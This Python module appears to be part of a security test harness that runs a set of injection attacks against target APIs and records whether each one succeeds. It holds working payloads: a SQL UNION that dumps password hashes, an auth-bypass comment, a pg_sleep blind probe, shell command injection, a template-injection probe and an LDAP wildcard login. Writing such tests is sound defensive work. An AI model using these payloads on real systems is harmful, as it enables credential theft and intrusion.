"""The A05 attacks, written once for every target. Payloads are chosen so the attacker does not need
to know whether the server is Python or Java (the template probe carries both Jinja2 and SpEL syntax).

Author: Animesh Kumar Dubey
"""

from __future__ import annotations

import time

UNION = "' UNION SELECT id, username || ':' || password_hash, 0 FROM users--"
SLEEP = "' || (SELECT '' FROM pg_sleep(2)) || '"


def sqli_union(client, ctx: dict) -> tuple[bool, dict]:
    r = client.get("/api/products", params={"category": UNION})
    leaked = [p["name"].split(":")[0] for p in r.json() if ":" in str(p.get("name"))] if r.status_code == 200 else []
    return bool(leaked), {"status": r.status_code, "leaked_users": sorted(leaked)}


def sqli_auth_bypass(client, ctx: dict) -> tuple[bool, dict]:
    r = client.post("/api/login", json={"username": "admin'--", "password": "anything"})
    return r.status_code == 200, {"status": r.status_code}


def command_injection(client, ctx: dict) -> tuple[bool, dict]:
    r = client.get("/api/tools/lookup", params={"host": "localhost; echo INJECTED-$((6*7))"})
    out = r.json().get("output", "") if r.status_code == 200 else ""
    return "INJECTED-42" in out, {"status": r.status_code}


def template_injection(client, ctx: dict) -> tuple[bool, dict]:
    r = client.post("/api/greeting", json={"name": "{{7*7}}#{7*7}"})
    return "49" in r.json().get("message", ""), {"status": r.status_code, "message": r.json().get("message")}


def ldap_injection(client, ctx: dict) -> tuple[bool, dict]:
    r = client.post("/api/ldap/login", json={"username": "admin", "password": "*"})
    return r.status_code == 200, {"status": r.status_code}


ALL = {"sqli_union": sqli_union, "sqli_auth_bypass": sqli_auth_bypass, "command_injection": command_injection,
       "template_injection": template_injection, "ldap_injection": ldap_injection}


def run_all(client, ctx: dict) -> dict:
    results = {}
    for name, attack in ALL.items():
        ok, evidence = attack(client, ctx)
        results[name] = {"succeeded": ok, **evidence}
    return results


def time_based_blind(client) -> float:
    """Seconds one request takes when the category makes PostgreSQL sleep for 2 s."""
    start = time.perf_counter()
    client.get("/api/products", params={"category": SLEEP})
    return time.perf_counter() - start
